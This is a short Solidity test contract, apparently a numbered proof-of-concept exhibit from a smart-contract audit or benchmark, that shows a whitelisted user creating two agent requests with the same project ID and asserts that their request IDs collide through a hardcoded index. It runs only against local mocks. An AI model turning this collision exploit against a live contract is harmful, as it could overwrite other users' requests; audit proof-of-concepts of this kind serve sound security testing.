// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address user = address(0xBEEF);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(user, 1);
        blueprint.addWhitelistAddress(user);

        bytes32 pid = keccak256("duplicate-whitelist-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://example.com/1";
        string memory url2 = "https://example.com/2";

        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid, prop, address(0), url1, 1);

        vm.prank(user);
        try blueprint.createAgentWithWhitelistUsers(pid, prop, address(0), url2, 1) returns (bytes32 req2) {
            assertEq(req1, req2, "requestID should collide via hardcoded index 0");
        } catch {
            revert("second whitelist create reverted; duplicate overwrite not reachable");
        }
    }
}
